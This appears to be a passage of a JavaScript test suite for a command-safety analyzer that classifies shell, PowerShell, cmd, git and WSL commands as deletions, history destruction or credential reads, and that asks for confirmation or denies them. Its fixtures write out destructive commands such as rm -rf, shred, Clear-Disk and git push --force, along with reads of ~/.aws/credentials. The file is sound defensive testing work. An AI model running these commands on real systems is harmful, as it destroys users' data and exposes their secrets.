import assert from 'node:assert/strict'
import fs from 'node:fs/promises'
import os from 'node:os'
import path from 'node:path'
import test from 'node:test'
import { resolveCommand } from '../dist/src/adapter/analysis/commands.js'
import { createExecutionAnalyzer } from '../dist/src/adapter/analysis/index.js'
import { collectEvidence } from '../dist/src/adapter/evidence/index.js'
import { decide } from '../dist/src/core/decision.js'

function command(executable, args, unit = {}) {
  const operations = []
  const children = []
  const candidates = []
  const gaps = []
  const commands = []
  const base = { context: { domain: 'host', platform: 'linux', cwd: '/fixture' }, origin: { entry: 'fixture' }, ...unit }
  const env = {
    operation(action, target, options) { operations.push({ action, target, ...options }) },
    child(input) {
      children.push(input)
      // 镜像管道：argv 子命令携带自身上下文重新进入目录。
      if (input.source?.kind === 'argv' && typeof input.source.executable === 'string') {
        resolveCommand(input.source.executable, input.source.args, { ...base, ...input }, env)
      }
    },
    candidate(kind, reason, knownScope) { candidates.push({ kind, reason, knownScope }) },
    gap(kind) { gaps.push(kind) },
    // 镜像管道 env.command：嵌套命令事实重新进入目录。
    command(name, commandArgs, opts = {}) { resolveCommand(name, commandArgs, { ...base, ...opts }, env) },
    step() {},
  }
  resolveCommand(executable, args, base, env)
  return { operations, children, candidates, gaps, commands }
}

test('递归删除识别子树，含带界通配符基址', () => {
  const direct = command('rm', ['-r', '--', 'build'])
  assert.deepEqual(direct.operations[0].target, { kind: 'subtree', root: 'build' })
  const pattern = command('rm', ['-r', '--', 'build/*.txt'], { patterns: [false, false, true] })
  assert.deepEqual(pattern.operations[0].target, { kind: 'pattern', base: '/fixture/build', pattern: '*.txt', dialect: 'posix' })
})

test('PowerShell 区分字面量操作数、模式与预览', () => {
  const literal = command('Remove-Item', ['-LiteralPath', '*.txt', '-WhatIf:$false'], { powershell: true })
  assert.deepEqual(literal.operations[0].target, { kind: 'exact', paths: ['*.txt'] })
  assert.equal(literal.operations[0].preview, false)
  const preview = command('Remove-Item', ['-Path', '*.txt', '-WhatIf'], { powershell: true })
  assert.equal(preview.operations[0].preview, true)
  assert.equal(preview.operations[0].target.kind, 'pattern')
})

test('PowerShell 逗号路径数组的每个元素都计入目标', () => {
  const removed = command('Remove-Item', ['-LiteralPath', 'a.txt', 'b.txt', 'c.txt'], { powershell: true })
  assert.deepEqual(removed.operations[0].target, { kind: 'exact', paths: ['a.txt', 'b.txt', 'c.txt'] })
  const read = command('Get-Content', ['-LiteralPath', 'a.txt', 'b.txt'], { powershell: true })
  assert.deepEqual(read.operations[0].target, { kind: 'exact', paths: ['a.txt', 'b.txt'] })
  const positionalRead = command('Get-Content', ['a.txt', 'b.txt'], { powershell: true })
  assert.deepEqual(positionalRead.operations[0].target, { kind: 'exact', paths: ['a.txt', 'b.txt'] })
})

test('存储 cmdlet 将选择器报告为证据请求并遵循预览', () => {
  const unit = { powershell: true, context: { domain: 'host', platform: 'win32', cwd: 'C:\\fixture' } }
  const operation = command('Clear-Disk', ['-Number', '0'], unit).operations[0]
  assert.deepEqual(operation.details, { deviceMutation: { diskNumber: 0 } })
  assert.equal(command('Format-Volume', ['-DriveLetter', 'C', '-WhatIf'], unit).operations.length, 0)
  assert.equal(command('Clear-Disk', ['-Number', null], unit).candidates[0].kind, 'unverified-effect')
})

test('Git 预览仅在终止符之前跟随可识别选项', () => {
  const preview = command('git', ['clean', '-ndx'])
  assert.equal(preview.operations[0].preview, true)
  const ordinary = command('git', ['clean', '-fd', '--', '-n'])
  assert.equal(ordinary.operations[0].preview, false)
  assert.equal(command('git', ['push', '--dry-run', '--force']).operations[0].preview, true)
  assert.equal(command('git', ['push', 'origin', 'HEAD:main']).operations.length, 0)
  assert.equal(command('git', ['push', 'origin', ':obsolete']).operations[0].action, 'git-history-destroy')
})

test('cat 行号开关不消耗文件操作数', () => {
  const result = command('cat', ['-n', 'fixture.txt'])
  assert.deepEqual(result.operations[0].target, { kind: 'exact', paths: ['fixture.txt'] })
})

test('原始输出命令仅对目的地发出写入意图', () => {
  const write = command('dd', ['if=source.img', 'of=destination.img']).operations[0]
  assert.equal(write.action, 'write-content')
  assert.deepEqual(write.target.paths, ['destination.img'])
  const truncate = command('truncate', ['--size', '0', '--', 'fixture.txt']).operations[0]
  assert.equal(truncate.action, 'truncate-content')
  assert.deepEqual(truncate.target.paths, ['fixture.txt'])
})

test('WSL 保留显式发行版、用户与 cwd，不继承主机路径', () => {
  const result = command('wsl.exe', ['-d', 'Fixture', '-u', 'runner', '--cd', '/fixture', '--exec', 'bash', 'example.sh'], {
    context: { domain: 'host', platform: 'win32', cwd: 'C:\\fixture' },
  })
  assert.deepEqual(result.children[0].context, { domain: 'wsl', platform: 'linux', cwd: '/fixture', user: 'runner', distribution: 'Fixture' })
  assert.deepEqual(result.children[0].source, { kind: 'argv', executable: 'bash', args: ['example.sh'] })
})

// --- 新增覆盖：find（F-01/F-02） -------------------------------------

test('find -delete 将匹配模式限定到 find 根', () => {
  const direct = command('find', ['.', '-name', '*.log', '-delete'])
  assert.equal(direct.operations[0].action, 'delete')
  assert.deepEqual(direct.operations[0].target, { kind: 'pattern', base: '/fixture', pattern: '*.log', dialect: 'posix' })
  assert.equal(direct.operations[0].recursive, true)
  const absolute = command('find', ['/var/log', '-maxdepth', '2', '-name', '*.tmp', '-delete'])
  assert.deepEqual(absolute.operations[0].target, { kind: 'pattern', base: '/var/log', pattern: '*.tmp', dialect: 'posix' })
})

test('根不可解析的 find 删除保留 knownScope', () => {
  const result = command('find', ['relative-dir', '-delete'], { context: { domain: 'host', platform: 'linux' } })
  assert.deepEqual(result.operations[0].target, { kind: 'unknown', reason: 'find-base-unresolved', knownScope: ['relative-dir'] })
})

test('无破坏性动作的 find 保持不动', () => {
  for (const args of [['.', '-name', '*.ts'], ['/tmp', '-maxdepth', '1', '-type', 'd'], ['.', '-name', '*.log', '-print']]) {
    const result = command('find', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

test('find -exec rm 成为以 find 根为范围的动态删除', () => {
  const plus = command('find', ['.', '-exec', 'rm', '-rf', '{}', '+'])
  assert.equal(plus.operations[0].action, 'delete')
  assert.deepEqual(plus.operations[0].target, { kind: 'unknown', reason: 'find-exec-targets', knownScope: ['/fixture'] })
  const escaped = command('find', ['.', '-name', '*.tmp', '-exec', 'rm', '-f', '{}', null])
  assert.deepEqual(escaped.operations[0].target, { kind: 'unknown', reason: 'find-exec-targets', knownScope: ['/fixture'] })
  assert.deepEqual(escaped.gaps, [])
})

test('其他程序或提示的 find -exec 绝不删除', () => {
  const listing = command('find', ['.', '-exec', 'ls', '{}', '+'])
  assert.deepEqual(listing.operations, [])
  assert.ok(listing.gaps.includes('unmodeled-command'))
  assert.deepEqual(command('find', ['.', '-exec', 'echo', '{}', ';']).operations, [])
  const interactive = command('find', ['.', '-exec', 'rm', '-i', '{}', ';'])
  assert.deepEqual(interactive.operations, [])
  assert.ok(interactive.gaps.includes('command-options'))
})

/** 针对 harness 操作的判定级检查：运行取证适配器与
 * 纯判定点，不触碰 fixture 文件系统。 */
async function decideOperations(operations, candidates = []) {
  const evidence = await collectEvidence(
    { status: 'complete', operations, candidates, gaps: [] },
    { isProtectedPath: () => false },
  )
  return decide(evidence, {})
}

/** DSR-031 用例的全管线驱动：真实分析器 + 真实 decide。
 * inventory 为空精确集，故这些断言只依赖
 * 操作/候选契约，而不依赖 fixture 文件系统内容。 */
const PIPELINE_CONTEXT = { domain: 'host', cwd: process.cwd(), platform: process.platform }
const EMPTY_INVENTORY = { kind: 'exact', count: 0, files: [], links: [], directories: [], roots: [], unknown: [] }
const pipelineAnalyzer = createExecutionAnalyzer()
test.after(() => pipelineAnalyzer.dispose())

async function evaluatePipeline(text, { language = 'bash' } = {}) {
  const analysis = await pipelineAnalyzer.analyze({
    source: { kind: 'inline', text }, language, context: PIPELINE_CONTEXT, origin: { entry: 'target-command' },
  })
  const decision = decide({
    analysisStatus: analysis.status,
    operations: analysis.operations,
    candidates: analysis.candidates,
    gaps: analysis.gaps,
    identities: [],
    inventory: EMPTY_INVENTORY,
    protectedHits: [],
    exemptions: [],
    issues: [],
  }, {})
  return { analysis, decision }
}

test('带动态谓词的 find 保持起始范围并动态确认', async () => {
  const result = command('find', ['.', '-name', null, '-delete'])
  assert.equal(result.operations[0].action, 'delete')
  assert.deepEqual(result.operations[0].target, { kind: 'unknown', reason: 'find-predicate-unresolved', knownScope: ['/fixture'] })
  assert.equal(result.operations[0].recursive, true)
  assert.deepEqual(result.candidates, [])
  const decision = await decideOperations(result.operations)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
})

test('动态起始点的 find 成为未验证效果候选', async () => {
  const result = command('find', [null, '-name', '*.log', '-delete'])
  assert.deepEqual(result.operations, [])
  assert.equal(result.candidates[0]?.kind, 'unverified-effect')
  assert.equal(result.candidates[0]?.knownScope, undefined)
  const decision = await decideOperations(result.operations, result.candidates)
  assert.equal(decision.kind, 'deny')
  assert.equal(decision.ruleId, 'execution.unverified-effect')
})

test('find 删除分档经范围回退后仍保持（回归）', async () => {
  const pattern = command('find', ['.', '-name', '*.log', '-delete'])
  assert.deepEqual(pattern.operations[0].target, { kind: 'pattern', base: '/fixture', pattern: '*.log', dialect: 'posix' })
  const decision = await decideOperations(pattern.operations)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
  const plain = command('find', ['.', '-name', '*.ts'])
  assert.deepEqual(plain.operations, [])
  assert.deepEqual(plain.candidates, [])
})

// --- 新增覆盖：xargs / parallel（F-03, D5） ---------------------------

test('带字面量破坏性 argv 的 xargs 与 parallel 保持流范围', () => {
  const piped = command('xargs', ['rm', '-rf'])
  assert.equal(piped.operations[0].action, 'delete')
  assert.deepEqual(piped.operations[0].target, { kind: 'unknown', reason: 'stream-fed-targets', knownScope: ['stdin stream', 'rm -rf'] })
  const parallel = command('parallel', ['rm', '-rf', ':::', 'a', 'b'])
  assert.deepEqual(parallel.operations[0].target, { kind: 'unknown', reason: 'stream-fed-targets', knownScope: ['stdin stream', 'rm -rf'] })
  const forced = command('xargs', ['-0', 'rm', '-f'])
  assert.deepEqual(forced.operations[0].target.knownScope, ['stdin stream', 'rm -f'])
})

test('xargs 与 parallel 绝不将动态或只读内层命令视为删除', () => {
  for (const [name, args] of [['xargs', ['echo']], ['xargs', ['wc', '-l']], ['parallel', ['ls', ':::', 'a', 'b']]]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
  const dynamic = command('xargs', [null, '-rf'])
  assert.deepEqual(dynamic.operations, [])
  assert.deepEqual(dynamic.candidates, [])
  assert.ok(dynamic.gaps.includes('unmodeled-command'))
})

// --- 新增覆盖：shred（F-04，负责人裁定） ------------------------------

test('shred 始终分档为删除，查询形态保持不动', () => {
  assert.deepEqual(command('shred', ['-u', 'secret.txt']).operations[0].target, { kind: 'exact', paths: ['secret.txt'] })
  assert.deepEqual(command('shred', ['-fzu', 'note.md']).operations[0].target, { kind: 'exact', paths: ['note.md'] })
  assert.deepEqual(command('shred', ['-n', '1', 'file']).operations[0].target, { kind: 'exact', paths: ['file'] })
  assert.deepEqual(command('shred', ['--help']).operations, [])
  assert.deepEqual(command('shred', ['--help']).gaps, [])
  assert.deepEqual(command('shred', ['-n', '1']).gaps, ['command-options'])
  assert.deepEqual(command('shred', []).gaps, ['command-options'])
})

// --- 新增覆盖：rsync（F-05） -------------------------------------------

test('rsync --delete 对目标树建模并遵循 -n', () => {
  const direct = command('rsync', ['-a', '--delete', 'src/', 'dst/'])
  assert.equal(direct.operations[0].action, 'delete')
  assert.deepEqual(direct.operations[0].target, { kind: 'subtree', root: 'dst/' })
  assert.equal(direct.operations[0].recursive, true)
  assert.deepEqual(direct.operations[0].details, { rsyncDelete: true })
  assert.deepEqual(command('rsync', ['--delete-during', 'src/', 'dst/']).operations[0].target, { kind: 'subtree', root: 'dst/' })
  assert.equal(command('rsync', ['-n', '--delete', 'src/', 'dst/']).operations[0].preview, true)
})

test('无删除标志或帮助输出的 rsync 绝不删除', () => {
  const plain = command('rsync', ['-a', 'src/', 'dst/'])
  assert.deepEqual(plain.operations, [])
  assert.deepEqual(plain.candidates, [])
  const help = command('rsync', ['--help'])
  assert.deepEqual(help.operations, [])
  assert.deepEqual(help.gaps, [])
})

// --- 新增覆盖：透明包装器（F-06, D5） ------------------------

test('透明包装器展开到内层命令且不产生额外候选', () => {
  for (const argv of [
    ['sudo', 'rm', '-rf', 'X'],
    ['timeout', '5', 'rm', '-rf', 'X'],
    ['nohup', 'rm', '-rf', 'X'],
    ['env', 'FOO=1', 'rm', '-rf', 'X'],
    ['command', 'rm', '-rf', 'X'],
    ['exec', 'rm', '-rf', 'X'],
    ['nice', '-n', '1', 'rm', '-rf', 'X'],
    ['stdbuf', '-oL', 'rm', '-rf', 'X'],
    ['sudo', 'env', 'FOO=1', 'timeout', '5', 'rm', '-rf', 'X'],
  ]) {
    const result = command(argv[0], argv.slice(1))
    assert.equal(result.operations[0]?.action, 'delete', JSON.stringify(argv))
    assert.deepEqual(result.operations[0]?.target, { kind: 'subtree', root: 'X' }, JSON.stringify(argv))
    assert.deepEqual(result.candidates, [], JSON.stringify(argv))
  }
})

test('动态内层程序的包装器链保持为缺口且无候选', () => {
  const dynamic = command('sudo', [null, 'rm', '-rf', 'X'])
  assert.deepEqual(dynamic.operations, [])
  assert.deepEqual(dynamic.candidates, [])
  assert.ok(dynamic.gaps.includes('unmodeled-command'))
  const lookup = command('command', ['-v', 'rm'])
  assert.deepEqual(lookup.operations, [])
  assert.deepEqual(lookup.gaps, [])
})

test('非破坏性包装器用法绝不产生操作或候选', () => {
  for (const [name, args] of [['sudo', ['ls']], ['timeout', ['5', 'sleep', '1']], ['env', ['FOO=1', 'make']], ['command', ['echo', 'hi']]]) {
    const result = command(name, args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
  }
})

// --- 新增覆盖：cmd 内联（F-09..F-11） ---------------------------------

test('cmd 内联删除族以 cmd 语义建模', () => {
  const rmdir = command('cmd', ['/c', 'rmdir', '/s', '/q', 'build'])
  assert.equal(rmdir.operations[0].action, 'delete')
  assert.deepEqual(rmdir.operations[0].target, { kind: 'subtree', root: 'build' })
  assert.equal(rmdir.operations[0].recursive, true)
  assert.deepEqual(command('cmd', ['/c', 'rd', '/s', '/q', 'C:\\tmp\\x']).operations[0].target, { kind: 'subtree', root: 'C:\\tmp\\x' })
  assert.deepEqual(command('cmd', ['/c', 'rmdir', '/s', '/q', 'C:\\']).operations[0].target, { kind: 'subtree', root: 'C:\\' })
  assert.deepEqual(command('cmd', ['/c', 'del', '/f', '/q', 'a.txt']).operations[0].target, { kind: 'exact', paths: ['a.txt'] })
  const recursive = command('cmd', ['/c', 'del', '/s', '/q', '*.log'])
  assert.equal(recursive.operations[0].target.kind, 'unknown')
  assert.deepEqual(recursive.operations[0].target.knownScope, ['files matching *.log in the working directory tree (del /s)'])
  assert.deepEqual(command('cmd', ['/c', 'del', 'a.txt']).operations[0].target, { kind: 'exact', paths: ['a.txt'] })
  const segments = command('cmd', ['/c', 'del a.txt & del b.txt'])
  assert.deepEqual(segments.operations.map((op) => op.target.paths[0]), ['a.txt', 'b.txt'])
})

test('未建模 cmd 文本保持缺口且绝不删除', () => {
  // 无正文的 `/k` 是裸交互提示：无文本、无事实。
  for (const args of [['/c', 'echo', 'hi'], ['/c', 'dir', 'C:\\'], ['/c', 'ver'], ['/k'], []]) {
    const result = command('cmd', args)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
    assert.ok(result.gaps.includes('cmd-inline'), JSON.stringify(args))
  }
  const help = command('cmd', ['/c', 'del', '/?'])
  assert.deepEqual(help.operations, [])
  assert.ok(help.gaps.includes('command-options'))
})

// --- 新增覆盖：git 子命令（F-12..F-18） ----------------------------

test('无 --cached 的 git rm 删除工作树路径', () => {
  const recursive = command('git', ['rm', '-r', 'src/legacy'])
  assert.deepEqual(recursive.operations[0].target, { kind: 'subtree', root: 'src/legacy' })
  assert.equal(recursive.operations[0].recursive, true)
  assert.deepEqual(command('git', ['rm', 'a.txt', 'b.txt']).operations[0].target, { kind: 'exact', paths: ['a.txt', 'b.txt'] })
  assert.equal(command('git', ['rm', '-r', '--cached', '.']).operations.length, 0)
  assert.equal(command('git', ['rm', '-n', 'src/legacy']).operations.length, 0)
  assert.equal(command('git', ['rm']).operations.length, 0)
})

test('git branch -D 报告 ref 范围，而 tag -d 是仅引用删除', () => {
  const branch = command('git', ['branch', '-D', 'feature'])
  assert.equal(branch.operations[0].action, 'git-restore')
  assert.deepEqual(branch.operations[0].target, { kind: 'unknown', reason: 'git-ref-scope', knownScope: ['refs/heads/feature'] })
  assert.equal(branch.operations[0].details.command, 'branch')
  // 删除 tag 只移除引用；不丢失任何提交或工作树状态。
  assert.deepEqual(command('git', ['tag', '-d', 'v1.0.0']).operations, [])
  assert.deepEqual(command('git', ['tag', '--delete', 'v1.0.0']).operations, [])
  for (const args of [['branch', '-d', 'merged-branch'], ['branch', 'newfeat'], ['branch'], ['branch', '-a'],
    ['tag', 'v1.2.0'], ['tag'], ['tag', '-l']]) {
    assert.deepEqual(command('git', args).operations, [], JSON.stringify(args))
  }
})

test('git push --delete 的 tag 引用是引用清理，而非历史销毁', () => {
  // 显式 tag ref 只移除引用；不销毁任何提交或工作树。
  assert.deepEqual(command('git', ['push', 'origin', '--delete', 'refs/tags/v1.0.0']).operations, [])
  assert.deepEqual(command('git', ['push', '--delete', 'origin', 'refs/tags/v1.0.0', 'refs/tags/v2.0.0']).operations, [])
  // 裸名称含糊（可能解析为分支），refs/heads/* 是分支
  // 引用，因此两者都留在灾难性历史销毁层级；混合情况也如此。
  assert.equal(command('git', ['push', 'origin', '--delete', 'v1.0.0']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', 'origin', '--delete', 'refs/heads/main']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', 'origin', '--delete', 'refs/tags/v1', 'refs/heads/main']).operations[0].action, 'git-history-destroy')
  // 短别名 `-d`（以及 `-fd` 这类组合短簇）遵循相同的
  // 引用类型规则：显式 tag 引用是引用清理，其他一律保持危险。
  assert.deepEqual(command('git', ['push', '-d', 'origin', 'refs/tags/v1']).operations, [])
  assert.equal(command('git', ['push', '-d', 'origin', 'main']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', '-d', 'origin', 'refs/heads/main']).operations[0].action, 'git-history-destroy')
  assert.deepEqual(command('git', ['push', '-fd', 'origin', 'refs/tags/v1']).operations, [])
  assert.equal(command('git', ['push', '-fd', 'origin', 'main']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', '-df', 'origin', 'refs/heads/main']).operations[0].action, 'git-history-destroy')
  // 附加到仅 tag 删除上的 force 仍是引用清理（删除 tag 引用
  // 不销毁提交）；--mirror 仍危险，因为它镜像并删除所有引用。
  assert.deepEqual(command('git', ['push', '--force', '--delete', 'origin', 'refs/tags/v1']).operations, [])
  assert.deepEqual(command('git', ['push', '--force-with-lease', '--delete', 'origin', 'refs/tags/v1']).operations, [])
  assert.deepEqual(command('git', ['push', '-f', '--delete', 'origin', 'refs/tags/v1']).operations, [])
  assert.equal(command('git', ['push', '--force', '--delete', 'origin', 'refs/heads/main']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', '--mirror', 'origin']).operations[0].action, 'git-history-destroy')
  // 其他危险 push 形态不变。
  assert.equal(command('git', ['push', 'origin', '--force']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', 'origin', '--mirror']).operations[0].action, 'git-history-destroy')
  assert.equal(command('git', ['push', '--force-with-lease', 'origin', 'main']).operations[0].action, 'git-history-destroy')
  // --dry-run 保持其预览语义。
  const preview = command('git', ['push', '--dry-run', 'origin', '--force'])
  assert.equal(preview.operations[0].preview, true)
  assert.equal(preview.operations[0].action, 'git-history-destroy')
})

test('git checkout 丢弃按 pathspec 或状态划定范围', () => {
  assert.deepEqual(command('git', ['checkout', '--', 'src/a.js']).operations[0].target, { kind: 'exact', paths: ['src/a.js'] })
  assert.deepEqual(command('git', ['checkout', 'HEAD', '--', 'src/app.ts']).operations[0].target, { kind: 'exact', paths: ['src/app.ts'] })
  const force = command('git', ['checkout', '--force', 'other-branch'])
  assert.equal(force.operations[0].action, 'git-restore')
  assert.deepEqual(force.operations[0].target, {
    kind: 'unknown', reason: 'git-state-scope',
    knownScope: ['working tree (branch switch discards local changes)'],
  })
  assert.equal(command('git', ['checkout', '-f', 'main']).operations.length, 1)
  // 不带 `--` 的 `git checkout <operand>` 含糊：git 将非 ref 操作数视为
  // pathspec（覆盖未提交更改），而 ref 操作数是分支切换，因此
  // 证据层必须解析它。
  const ambiguous = command('git', ['checkout', 'apps'])
  assert.equal(ambiguous.operations[0].action, 'git-restore')
  assert.deepEqual(ambiguous.operations[0].target, { kind: 'unknown', reason: 'git-checkout-ambiguous' })
  assert.equal(ambiguous.operations[0].details.command, 'checkout')
  assert.deepEqual(command('git', ['checkout', 'main']).operations[0].target, { kind: 'unknown', reason: 'git-checkout-ambiguous' })
  assert.deepEqual(command('git', ['checkout', '.']).operations[0].target, { kind: 'unknown', reason: 'git-checkout-ambiguous' })
  for (const args of [['checkout', '-b', 'newfeat'], ['checkout', '--orphan', 'x'],
    ['checkout', '--force', '--merge', 'main'], ['checkout', '--patch', 'main'],
    ['switch', 'main'], ['switch', '-c', 'feat'],
    ['reset'], ['reset', '--soft', 'HEAD~1']]) {
    assert.deepEqual(command('git', args).operations, [], JSON.stringify(args))
  }
})

test('git switch --discard-changes 与 reset --merge 报告状态范围', () => {
  const sw = command('git', ['switch', '--discard-changes', 'main'])
  assert.deepEqual(sw.operations[0].target, {
    kind: 'unknown', reason: 'git-state-scope',
    knownScope: ['working tree (branch switch discards local changes)'],
  })
  assert.equal(sw.operations[0].details.command, 'switch')
  assert.deepEqual(command('git', ['switch', '--force', 'main']).operations[0].target.reason, 'git-state-scope')
  const reset = command('git', ['reset', '--merge', 'HEAD~1'])
  assert.deepEqual(reset.operations[0].target, { kind: 'unknown', reason: 'git-state-scope', knownScope: ['merge state / uncommitted changes'] })
  assert.equal(reset.operations[0].details.command, 'reset')
  assert.equal(command('git', ['reset', '--merge']).operations.length, 1)
  // 既有行为回归守卫（D6）。
  assert.equal(command('git', ['merge', '--ff-only', 'main']).operations.length, 0)
  assert.equal(command('git', ['reflog']).operations.length, 0)
  assert.equal(command('git', ['status']).operations.length, 0)
  assert.equal(command('git', ['reset', '--hard']).operations[0].action, 'git-history-destroy')
})

// --- 新增覆盖：波浪号（F-24） ---------------------------------------------

test('波浪号操作数展开为主机主目录', () => {
  const home = os.homedir()
  const win = { context: { domain: 'host', platform: 'win32', cwd: 'C:\\fixture' } }
  const remove = command('rm', ['-rf', '~/proj'], win)
  assert.deepEqual(remove.operations[0].target, { kind: 'subtree', root: path.win32.join(home, 'proj') })
  const read = command('Get-Content', ['~/.aws/credentials'], { ...win, powershell: true })
  assert.equal(read.operations[0].action, 'read-content')
  assert.deepEqual(read.operations[0].target, { kind: 'exact', paths: [path.win32.join(home, '.aws', 'credentials')] })
  const posix = command('cat', ['~/.aws/credentials'])
  assert.deepEqual(posix.operations[0].target, { kind: 'exact', paths: [path.posix.join(home, '.aws', 'credentials')] })
})

test('波浪号用户形式与加引号波浪号绝不展开为主目录', () => {
  const user = command('rm', ['-rf', '~bob/x'])
  assert.ok(user.gaps.includes('tilde-user'))
  assert.equal(user.operations[0].target.kind, 'unknown')
  const quoted = command('cat', ['~/.aws/credentials'], {
    context: { domain: 'host', platform: 'linux', cwd: '/fixture' },
    literalOperands: [true],
  })
  assert.deepEqual(quoted.operations[0].target, { kind: 'exact', paths: ['~/.aws/credentials'] })
})

// --- 新增覆盖：非主机域（F-33, D2） -------------------------------

test('非主机域删除避开主机目标并列出域范围', () => {
  const wsl = command('rm', ['-rf', '/tmp/x'], { context: { domain: 'wsl', platform: 'linux', cwd: '/tmp' } })
  assert.deepEqual(wsl.operations[0].target, { kind: 'unknown', reason: 'non-host-domain', knownScope: ['wsl: /tmp/x (recursive)'] })
  const exact = command('rm', ['a.txt', 'b.txt'], { context: { domain: 'wsl', platform: 'linux', cwd: '/tmp' } })
  assert.deepEqual(exact.operations[0].target, { kind: 'unknown', reason: 'non-host-domain', knownScope: ['wsl: a.txt', 'wsl: b.txt'] })
  const bare = command('rm', ['-rf'], { context: { domain: 'wsl', platform: 'linux', cwd: '/tmp' } })
  assert.deepEqual(bare.operations, [])
  assert.ok(bare.gaps.includes('command-options'))
  assert.deepEqual(command('rm', ['-rf', '/tmp/x']).operations[0].target, { kind: 'subtree', root: '/tmp/x' })
})

// --- 新增覆盖：wsl 载荷分析（事故 2026-11-14） --------------

const win32Unit = { context: { domain: 'host', platform: 'win32', cwd: 'C:\\fixture' } }

test('不带 --exec 的 wsl 分析发行版命令行', () => {
  const direct = command('wsl', ['-d', 'Ubuntu', 'rm', '-rf', '/tmp/x'], win32Unit)
  assert.deepEqual(direct.children[0].context, { domain: 'wsl', platform: 'linux', distribution: 'Ubuntu' })
  assert.deepEqual(direct.children[0].source, { kind: 'argv', executable: 'rm', args: ['-rf', '/tmp/x'] })
  const shell = command('wsl', ['-d', 'Ubuntu', 'bash', '-lc', 'rsync -a --delete /mnt/e/src/ "$dst/"'], win32Unit)
  // argv 子命令重新进入目录，解释器包装器在其中提取
  // 内联脚本为 wsl 域内的 bash 子单元。
  assert.deepEqual(shell.children[0].source, { kind: 'argv', executable: 'bash', args: ['-lc', 'rsync -a --delete /mnt/e/src/ "$dst/"'] })
  assert.equal(shell.children[1].source.kind, 'inline')
  assert.equal(shell.children[1].language, 'bash')
  assert.equal(shell.children[1].source.text, 'rsync -a --delete /mnt/e/src/ "$dst/"')
  assert.equal(shell.children[1].context.domain, 'wsl')
  const afterTerminator = command('wsl', ['--', 'rm', '-rf', '/tmp/x'], win32Unit)
  assert.deepEqual(afterTerminator.children[0].source, { kind: 'argv', executable: 'rm', args: ['-rf', '/tmp/x'] })
})

test('wsl 管理与查询开关保持覆盖缺口且无操作', () => {
  for (const args of [['--list', '--verbose'], ['--shutdown'], ['--status'], ['--running'], ['--version'], ['-h'], ['-t', 'Ubuntu']]) {
    const result = command('wsl', args, win32Unit)
    assert.deepEqual(result.operations, [], JSON.stringify(args))
    assert.deepEqual(result.children, [], JSON.stringify(args))
    assert.deepEqual(result.candidates, [], JSON.stringify(args))
    assert.ok(result.gaps.includes('wsl-shell'), JSON.stringify(args))
  }
  const bare = command('wsl', [], win32Unit)
  assert.ok(bare.gaps.includes('wsl-shell'))
  assert.deepEqual(bare.operations, [])
})

test('wsl --unregister 确认发行版删除', async () => {
  const literal = command('wsl', ['--unregister', 'Ubuntu'], win32Unit)
  assert.equal(literal.operations[0].action, 'delete')
  assert.deepEqual(literal.operations[0].target, { kind: 'unknown', reason: 'wsl-distro-remove', knownScope: ['wsl --unregister Ubuntu'] })
  const decision = await decideOperations(literal.operations)
  assert.equal(decision.kind, 'confirm')
  assert.equal(decision.ruleId, 'data.delete.dynamic')
  const attached = command('wsl', ['--unregister=Ubuntu'], win32Unit)
  assert.deepEqual(attached.operations[0].target.knownScope, ['wsl --unregister Ubuntu'])
  // 动态发行版名仍识别该删除；形状保持为范围。
  const dynamic = command('wsl', ['--unregister', null], win32Unit)
  assert.deepEqual(dynamic.operations[0].target, { kind: 'unknown', reason: 'wsl-distro-remove', knownScope: ['wsl --unregister (unresolved distribution)'] })
  // 裸调用是用法错误：仅缺口，不编造确认。
  const bare = command('wsl', ['--unregister'], win32Unit)
  assert.deepEqual(bare.operations, [])
  assert.deepEqual(bare.candidates, [])
  assert.ok(bare.gaps.includes('wsl-shell'))
})

// --- 新增覆盖：rsync 不可解析目的地（事故 2026-11-14） ----

test('目的地不可解析的 rsync --delete 按命令形状确认', () => {
  const dynamic = command('rsync', ['-a', '--delete', '/mnt/e/src/', null])
  assert.equal(dynamic.operations[0].action, 'delete')
  assert.deepEqual(dynamic.operations[0].target, {
    kind: 'unknown',
    reason: 'rsync-delete-target',
    knownScope: ['rsync --delete /mnt/e/src/ -> (unresolved destination expression)'],
  })
  assert.deepEqual(dynamic.operations[0].details, { rsyncDelete: true })
  // 字面量目的地的动态源保持可枚举层级。
  const literal = command('rsync', ['--delete', null, '/tmp/build/'])
  assert.deepEqual(literal.operations[0].target, { kind: 'subtree', root: '/tmp/build/' })
  const preview = command('rsync', ['-n', '--delete', '/mnt/e/src/', null])
  assert.equal(preview.operations[0].preview, true)
})

// --- heredoc 供给的 stdin 脚本 --------------------------------------------------

test('heredoc 供给的 POSIX shell 解释器将正文作为其脚本分析', () => {
  const body = 'rm -rf /tmp/x\n'
  const bash = command('bash', [], { heredocs: [{ operator: '<<', body }] })
  assert.equal(bash.children[0].source.kind, 'inline')
  assert.equal(bash.children[0].source.text, body)
  assert.equal(bash.children[0].language, 'bash')
  assert.equal(bash.children[0].context.domain, 'host')
  assert.deepEqual(bash.operations, [])
  const sh = command('sh', [], { heredocs: [{ operator: '<<-', body }] })
  assert.equal(sh.children[0].language, 'posix')
  for (const name of ['dash', 'zsh', 'ksh']) {
    const result = command(name, [], { heredocs: [{ operator: '<<', body }] })
    assert.equal(result.children[0].language, 'posix', name)
    assert.equal(result.children[0].source.text, body, name)
  }
  const stdio = command('bash', ['-s'], { heredocs: [{ operator: '<<', body }] })
  assert.equal(stdio.children[0].source.text, body)
